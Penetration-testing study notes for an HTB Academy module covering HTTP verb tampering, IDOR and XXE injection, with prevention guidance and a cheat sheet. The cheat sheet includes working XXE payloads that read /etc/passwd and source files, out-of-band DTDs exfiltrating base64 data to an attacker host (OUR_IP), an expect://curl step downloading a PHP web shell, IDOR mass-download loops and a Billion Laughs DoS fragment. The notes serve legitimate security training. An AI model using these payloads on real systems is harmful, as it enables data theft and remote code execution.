---
title: "Web Attacks"
description: "CPTS field notes for HTB Academy module 23, Web Attacks: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Covers three distinct, high-impact web vulnerability classes in depth: **HTTP Verb Tampering** (exploiting web server/app misconfiguration around which HTTP methods are checked), **Insecure Direct Object References (IDOR)** (exploiting weak/missing object-level access control, from basic enumeration through chained privilege escalation), and **XML External Entity (XXE) Injection** (exploiting unsafe XML parsing, local file disclosure, source code exfiltration, RCE, SSRF, DoS, and fully blind/OOB exfiltration). Each section progresses from detection through exploitation to a dedicated prevention section.

## Key Concepts

### HTTP Verb Tampering
- **Root cause #1: insecure web server configuration**: authorization rules scoped to specific HTTP verbs (e.g. Apache `<Limit GET POST>...</Limit>`) leave every OTHER verb (HEAD, PUT, DELETE, OPTIONS, PATCH) completely unauthenticated; `HEAD` is especially dangerous since it's identical to GET server-side (triggers the same backend logic) but returns no response body, so it's often enabled by default and easy to overlook.
- **Root cause #2: insecure coding (more common in the wild)**: a security filter checks only one HTTP method's parameters (e.g. `$_POST['code']` in a sanitization regex) while the function that actually executes the query reads from a broader source (e.g. `$_REQUEST['code']`, which includes GET too); switching the request method lets the malicious input bypass the filter entirely while still reaching the vulnerable sink.
- **9 HTTP verbs** total; beyond GET/POST: `HEAD` (GET without body), `PUT` (writes payload to a location), `DELETE` (deletes a resource), `OPTIONS` (lists accepted methods, the primary recon tool for this attack), `PATCH` (partial resource modification).
- **Recon workflow**: identify a restricted page/function -> confirm current method via Burp -> use `curl -i -X OPTIONS <url>` to see the server's `Allow:` header (lists every accepted verb) -> use Burp's "Change Request Method" to systematically try each listed verb against the restricted function, watching for the 401/filter message disappearing.
- **Prevention**: never scope authorization/filters to a specific verb: use framework-safe "except" keywords that cover all methods minus explicit exceptions (Apache `LimitExcept`, Tomcat `http-method-omission`, ASP.NET `add`/`remove`); disable HEAD unless explicitly needed; ensure security-filter functions and execution-sink functions read from the exact same HTTP-parameter source (e.g. always `$_REQUEST`, never mix `$_GET`/`$_POST` between the two); PHP `$_REQUEST['param']`, Java `request.getParameter('param')`, C# `Request['param']` are the "covers everything" equivalents to standardize on.

### Insecure Direct Object References (IDOR)
- **What makes it a vulnerability**: exposing a direct reference (sequential ID, filename, URL param) is not itself the bug: the bug is the **lack of back-end access control** verifying the requester is authorized for that specific object. Direct references just make the underlying broken access control trivially exploitable/enumerable.
- **Impact spectrum**: **Information Disclosure** (reading other users' private files/data) up to **Insecure Function Calls** (calling admin-only APIs/functions as a low-priv user, password resets, role changes, user creation/deletion) which can lead to full account takeover or application compromise. IDOR is pervasive even in major platforms (Facebook, Instagram, Twitter have had such bugs) because a comprehensive access-control system touching every object is architecturally hard to get right.
- **Identifying IDORs**:
  - URL parameters/API endpoints with obvious object references (`?uid=1`, `?filename=file_1.pdf`): try incrementing/fuzzing.
  - **AJAX calls in front-end JS**: admin-only or hidden functions are often still present client-side (just not linked/shown in the UI): reading the JS reveals the endpoint and its expected parameters even if the UI never exposes them to a non-admin user.
  - **Hashed/encoded references**: a base64-encoded reference is trivially reversible (decode, modify, re-encode); an MD5 (or similar) hashed reference initially looks secure, BUT if the hash is computed **client-side in JS** (a common mistake with frameworks like Angular/React/Vue), reading that JS reveals exactly what's being hashed (e.g. `CryptoJS.MD5(btoa(uid))`, base64 the UID, then MD5 it) letting you recompute valid references for any UID: this is "Function Disclosure," a specific instance of the broader front-end-trust mistake.
  - **Comparing user roles across accounts**: register/use two separate accounts, diff their API calls and object references, to understand exactly how an identifier is derived or scoped: useful when a single account's data doesn't reveal the pattern.
- **Static file IDOR**: predictable file-naming schemes (e.g. `Invoice_<uid>_<month>_<year>.pdf`) allow guessing filenames directly, without needing the parameter-based reference at all.
- **Mass enumeration**: once a working per-object pattern is known (plain ID, computed hash, etc.), script it: `curl`/`grep -oP` to extract links from a listing page in a loop over candidate IDs, then `wget` each discovered file; or compute a hash for each ID (`echo -n $i | base64 -w0 | md5sum`) and loop a POST request per computed hash. Burp Intruder / ZAP Fuzzer are GUI alternatives to a hand-rolled script.
- **Hidden/trusted parameters in API payloads**: API requests (e.g. a profile-update PUT) often carry extra JSON fields beyond what the UI form exposes: `uid`, `uuid`, `role`; some of which the client should never be trusted to set. If `role` (or similar) is read from a cookie or request body rather than derived server-side from the authenticated session, it's directly tamperable.
- **Chaining two IDORs**: an Information Disclosure IDOR (leaking another user's full record, including a value like `uuid` that an Insecure Function Call IDOR independently validates) can unlock the Insecure Function Call IDOR that was otherwise blocked: e.g. leak admin's record via a GET-based info-disclosure bug to learn a privileged role name, then self-assign that role via a PUT-based function-call bug that doesn't validate role changes server-side. Once privileged, mass-assignment attacks become possible (e.g. bulk-editing every user's email or injecting an XSS payload into every profile).
- **Prevention: Object-Level Access Control**: implement RBAC mapped to every object/resource, validated purely server-side from the authenticated session/token; NEVER trust a role or ownership claim carried in the client's own request (cookie or JSON body), since that is exactly what IDOR privilege-escalation exploits. Example safe pattern: `allow read, write: if user.isAuth == true && (user.uid == userId || user.roles == 'admin')` where `user.*` comes from server-validated session state, not client input.
- **Prevention: Secure Object Referencing**: even with solid access control, avoid clear-text sequential IDs; use strong unique references (UUID v4) generated and stored server-side (never computed/hashed client-side) and mapped internally to the real object. Note: UUIDs alone don't fix broken access control (they just make it harder to enumerate/detect); access control is the primary fix, unique references are the secondary layer.

### XML External Entity (XXE) Injection
- **XML fundamentals**: element tree structure (root + child elements), Tags, Entities (XML "variables," referenced as `&name;`), Elements, Attributes, Declaration (`<?xml version="1.0" encoding="UTF-8"?>`), reserved characters needing entity-escaping (`<` `>` `&` `"` -> `&lt;` `&gt;` `&amp;` `&quot;`), comments (`<!-- -->`).
- **DTD (Document Type Definition)**: validates XML structure: can be inline, or referenced externally via `SYSTEM "path"` or `SYSTEM "URL"` (or `PUBLIC`, for publicly declared standards); conceptually similar to how HTML references external JS/CSS.
- **Entities**: defined via `<!ENTITY name "value">` inside a DTD, referenced as `&name;`. **External entities** reference a file or URL via `SYSTEM`: `<!ENTITY name SYSTEM "file:///path">` or `SYSTEM "http://host/resource"`: when server-side XML parsing resolves these (e.g. in a SOAP API or web form), the referenced local file's content gets substituted in, which is the root of XXE exploitation.
- **Identifying XXE**: find any endpoint accepting XML input (a form submitting XML, a documented SOAP/XML API): even apps that default to JSON may still accept XML if you change `Content-Type` to `application/xml` and convert the payload, which can reveal an unintentionally-exposed XXE surface. Confirm by injecting a custom internal entity (`<!ENTITY company "Inlane Freight">`) into a reflected field and seeing if `&company;` gets replaced with your value rather than printed literally.
- **Local File Disclosure**: once internal entity injection is confirmed, switch to an external entity (`SYSTEM "file:///etc/passwd"`) referencing a sensitive file: its content replaces the entity in the response. Works great for plain-text files; useful for SSH keys, config files, credentials. In some Java apps, pointing at a directory instead of a file yields a directory listing.
- **Reading source code (CDATA-free method, PHP only)**: a file containing XML special characters (`<`, `>`, `&`, i.e. most source code) breaks a plain external-entity reference. PHP's `php://filter/convert.base64-encode/resource=<file>` wrapper sidesteps this: the base64 output is XML-safe, decode it afterward (e.g. in Burp's Inspector panel).
- **Advanced exfiltration via CDATA (any backend, including binary data)**: wrap the external file content in `<![CDATA[ ... ]]>` so the parser treats it as raw, unescaped data: but XML forbids directly joining an internal CDATA-boundary entity with an external file entity. Workaround: use **XML Parameter Entities** (`%name;`, usable only within the DTD); referencing them from an externally-hosted DTD file makes all of them "external," allowing them to be joined (`<!ENTITY joined "%begin;%file;%end;">`). Requires hosting a small `.dtd` file on attacker infrastructure and referencing it (`<!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd">`); this is the general-purpose, framework-agnostic source-disclosure technique (vs. the PHP-only base64-filter trick above).
- **Error-Based XXE**: when the response reflects none of the XML input (nothing to read directly), but the backend leaks unhandled runtime errors (e.g. PHP errors with exception handling disabled), deliberately trigger an XML error that includes your target data in the error message: define a parameter entity referencing a non-existent entity alongside your file entity (`<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">`), hosted in an external DTD, then reference both `%remote;` and `%error;`; the resulting parse error string includes the file's content.
- **RCE via XXE**: easiest wins are locating SSH keys or triggering a Windows NTLM hash-capture callback. For PHP specifically, `expect://` wrapper enables direct command execution (`expect://id`) IF the rare `expect` PHP module is installed/enabled: but complex commands or missing output visibility make this unreliable. **Most practical RCE method**: use `expect://curl$IFS-O$IFS'http://OUR_IP/shell.php'` (spaces replaced with `$IFS` since literal spaces/certain characters like `|`, `>`, `{` break XML syntax) to pull down a hosted PHP web shell onto the target, then interact with it normally for full command execution.
- **Other XXE-enabled attacks**: **SSRF** (same External Entity mechanism can probe internal-only ports/services, see the Server-Side Attacks module for full SSRF technique coverage); **DoS via Billion-Laughs-style entity expansion** (nested self-referencing entities multiplying exponentially, e.g. 10 levels of 10x nesting = 10 billion repetitions, exhausting server memory): largely mitigated by modern parsers (e.g. Apache) that detect and block entity self-reference loops.
- **Blind XXE / Out-of-Band (OOB) Data Exfiltration**: when there's NEITHER reflected XML output NOR visible errors: the full-blind case. Technique: base64-encode the target file via the PHP filter wrapper as a parameter entity, then build another parameter entity that makes the SERVER itself issue an outbound HTTP request to attacker infrastructure with the encoded content as a query parameter (`<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">`), referenced via `<root>&content;</root>`; a listener (e.g. a one-line PHP script logging+decoding the `content` GET param) captures and decodes the exfiltrated data purely from the resulting callback request, with no response-body reflection needed at all. DNS-based OOB (encoding data as a subdomain, captured via `tcpdump`) is a documented but more advanced alternative when HTTP egress itself is blocked.
- **Automated blind exfiltration: XXEinjector**: a Ruby tool automating basic XXE, CDATA exfiltration, error-based XXE, and OOB blind XXE. Workflow: save a raw HTTP request to a file with `XXEINJECT` marking the injection point (just the XML declaration line + marker, not full body), then run `ruby XXEinjector.rb --host=<IP> --httpport=<port> --file=<reqfile> --path=<target file> --oob=http --phpfilter`; exfiltrated (and automatically decoded) file content lands in the tool's `Logs/` directory.
- **Prevention: fix the real root cause (outdated XML libraries)**: unlike most injection classes, XXE is rarely a hand-written-code mistake; it's almost always an outdated/insecurely-configured XML parsing library (the app code itself usually never manually processes raw XML). PHP's `libxml_disable_entity_loader()` is deprecated/discouraged specifically because its unsafe use enabled XXE historically; check OWASP's XXE Prevention Cheat Sheet for a full library-by-library list. This extends beyond core XML parsing to ANY component that parses XML internally; SOAP libraries, SVG image processors, PDF processors, etc.; all need to stay current, same as any other dependency (npm packages, etc.).
- **Prevention: safe XML parser configuration** (defense-in-depth if a library can't be updated immediately): disable custom DTDs entirely, disable External Entity resolution, disable Parameter Entity processing, disable XInclude support, and guard against entity self-reference loops (DoS). Also disable displaying raw runtime/exception errors in production (closes off Error-Based XXE as a side channel).
- **Prevention: architectural**: where feasible, avoid XML-based data formats/APIs altogether in favor of JSON/YAML and REST instead of SOAP; eliminates the entire vulnerability class by removing XML parsing from the attack surface. A WAF is an additional layer, never a substitute for fixing the underlying library/configuration.

## Tools & Commands
Official module cheatsheet, extended with commands demonstrated across all 18 sections:

### HTTP Verb Tampering

```
curl -i -X OPTIONS http://SERVER_IP:PORT/                   # discover all accepted HTTP methods via the Allow: header
# Burp Suite: right-click intercepted request -> Change Request Method -> try HEAD/PUT/DELETE/OPTIONS/PATCH
# Vulnerable Apache config example (auth scoped to GET/POST only, HEAD bypasses it):
#   <Limit GET POST>
#       Require valid-user
#   </Limit>
# Safe fix -- LimitExcept (Apache), http-method-omission (Tomcat), add/remove (ASP.NET)
```

### IDOR -- basic identification/encoding

```
md5sum                                                        # MD5 hash a string (test candidate reference values)
base64                                                        # base64 encode/decode a reference
echo -n 1 | md5sum                                            # test whether a plain value matches an observed hash
echo -n 1 | base64 -w 0 | md5sum                              # reproduce a client-side btoa(uid) -> MD5 chain (-w0 avoids newline)
```

### IDOR -- mass enumeration (static/plain references)

```
curl -s "http://SERVER_IP:PORT/documents.php?uid=3" | grep "<li class='pure-tree_link'>"
curl -s "http://SERVER_IP:PORT/documents.php?uid=3" | grep -oP "/documents.*?.pdf"
# Full mass-download loop:
#!/bin/bash
url="http://SERVER_IP:PORT"
for i in {1..10}; do
        for link in $(curl -s "$url/documents.php?uid=$i" | grep -oP "/documents.*?.pdf"); do
                wget -q $url/$link
        done
done
```

### IDOR -- mass enumeration (hashed references)

```
for i in {1..10}; do echo -n $i | base64 -w 0 | md5sum | tr -d ' -'; done   # precompute hashes for a uid range
#!/bin/bash
for i in {1..10}; do
    for hash in $(echo -n $i | base64 -w 0 | md5sum | tr -d ' -'); do
        curl -sOJ -X POST -d "contract=$hash" http://SERVER_IP:PORT/download.php
    done
done
```

### XXE -- basic entity confirmation

```
<!DOCTYPE email [ <!ENTITY company "Inlane Freight"> ]>                    # internal entity, confirm injection works
&company;                                                                   # reference it in the reflected field
```

### XXE -- local file disclosure

```
<!DOCTYPE email [ <!ENTITY company SYSTEM "file:///etc/passwd"> ]>         # read a local file
<!DOCTYPE email [ <!ENTITY company SYSTEM "http://localhost/email.dtd"> ]> # reference an external entity via URL
```

### XXE -- PHP source code disclosure (base64 filter)

```
<!DOCTYPE email [ <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
```

### XXE -- CDATA + parameter entity source disclosure (any backend)

```
echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd && python3 -m http.server 8000
# target payload:
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA[">
  <!ENTITY % file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY % end "]]>">
  <!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %xxe;
]>
<email>&joined;</email>
```

### XXE -- error-based exfiltration

```
# hosted xxe.dtd content:
<!ENTITY % file SYSTEM "file:///etc/hosts">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
# target payload:
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
```

### XXE -- RCE

```
echo '<?php system($_REQUEST["cmd"]);?>' > shell.php && sudo python3 -m http.server 80
<!DOCTYPE email [ <!ENTITY company SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'"> ]>   # download webshell, then interact via ?cmd=
# simple RCE output test (if expect module present and output visible): expect://id
```

### XXE -- DoS (Billion Laughs, largely mitigated by modern parsers)

```
<!DOCTYPE email [
  <!ENTITY a0 "DOS" >
  <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
  <!-- ... repeated nesting up to a10 ... -->
]>
```

### XXE -- Blind / OOB exfiltration

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">
<root>&content;</root>
# minimal PHP OOB listener (index.php):
#   <?php if(isset($_GET['content'])){ error_log("\n\n" . base64_decode($_GET['content'])); } ?>
php -S 0.0.0.0:8000
```

### XXE -- automated (XXEinjector)

```
git clone https://github.com/enjoiz/XXEinjector.git
ruby XXEinjector.rb --host=OUR_IP --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter
cat Logs/<target_ip>/etc/passwd.log                          # exfiltrated + decoded content lands here
```

## Enumeration
- **Verb Tampering**: intercept any authenticated/filtered request, run `OPTIONS` to enumerate accepted verbs, then try each one against the restricted function via Burp's Change Request Method.
- **IDOR**: inspect every URL parameter/API call/AJAX call/cookie for an object reference pattern; decode anything base64-looking; check front-end JS for client-side hash computation revealing the hashing formula; register multiple accounts to diff behavior.
- **XXE**: find any form/API accepting XML (or willing to accept it via a `Content-Type` swap); test with a harmless internal entity first to confirm injection before escalating to external entities.

## Exploitation / Technique Walkthrough
1. **Verb Tampering**: confirm the restriction's actual HTTP method via Burp -> `OPTIONS` request to list all accepted verbs -> try each (HEAD especially) against the restricted endpoint/filter.
2. **IDOR**: identify a direct object reference -> test incrementing/changing it -> if hashed/encoded, find the client-side formula or reverse the encoding -> mass-enumerate via script/Intruder -> check for insecure API function calls (hidden JSON params like `role`) -> chain an information-disclosure leak into an insecure function call for privilege escalation.
3. **XXE**: find an XML input point -> confirm with an internal entity -> escalate to external entity local file read -> if source-disclosure needed, try PHP base64 filter first, else CDATA+parameter-entity method -> if no output reflected, check for errors (error-based method) -> if nothing at all, go fully blind/OOB -> consider RCE (webshell download via `expect://curl`), SSRF, or DoS depending on goals.

## Privilege Escalation Notes
- Verb Tampering / IDOR: primarily application-layer privilege escalation (bypassing authz, gaining admin role) rather than OS-level: but IDOR insecure-function-call chains can lead to full application takeover.
- XXE: RCE via `expect://` or webshell delivery lands a web-server-user shell; proceed to **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26) from there. XXE can also directly disclose SSH keys/credentials for a more direct foothold.

## Cheat Sheet / Quick Reference
- Always run `OPTIONS` first on a restricted endpoint: it tells you exactly which verbs are worth trying, no guessing needed.
- `$_REQUEST` (PHP) vs `$_GET`/`$_POST` mismatch between a security filter and its execution sink is the single most common root cause of code-level Verb Tampering: look for it specifically when source is available.
- For IDOR, always check the front-end JS before assuming a hashed reference is unbreakable: client-side hash computation is a very common mistake.
- IDOR chaining pattern: leak data via GET (info disclosure) -> use that leaked data to unlock PUT/POST/DELETE (insecure function call).
- For XXE: PHP base64 filter trick is fastest for PHP source disclosure; CDATA + parameter entities is the general-purpose method that works on any backend/file type.
- When nothing reflects and no errors show for XXE, go straight to OOB (blind): don't waste time retrying the basic/error methods.
- `$IFS` substitution for spaces (and avoiding `|`, `>`, `{`) is required when building command strings inside XML payloads (e.g. the `expect://curl` RCE technique) to avoid breaking XML syntax.

## Related HTB Machines / Labs
- Module's own per-technique exercises: File Manager (Verb Tampering, Basic Auth bypass + security filter bypass), Employee Manager (IDOR, documents, contracts, profile API, admin privilege escalation), Contact Form app with `/error` and `/blind` variants (XXE, basic, error-based, fully blind OOB).
- Module's own Skills Assessment: social networking web app pentest combining multiple vulnerabilities from all three classes covered in this module.

## Gotchas & Lessons Learned
- HEAD requests return no body but still trigger full backend logic: a classic blind spot in server configs that only "protect" GET/POST.
- A hashed-looking reference (MD5, SHA, etc.) is not automatically secure: always check whether the hash is computed client-side before concluding it's a dead end.
- UUIDs reduce IDOR discoverability but do NOT replace proper access control: a broken authz check is still exploitable even with unique references, just harder to enumerate blindly.
- XXE source-disclosure via raw file read silently fails (empty output) when the target file contains XML-reserved characters (most code): don't mistake this for "not vulnerable"; switch to the base64 filter or CDATA method instead.
- Modern XML parsers (e.g. recent Apache) block entity self-reference loops by default: don't expect the classic Billion Laughs DoS payload to work against current infrastructure; it's still worth knowing for legacy targets.
- `php://expect` RCE only works if the (uncommon) `expect` module is installed/enabled: don't rely on it as a first attempt; the webshell-download-via-curl method is far more broadly reliable.
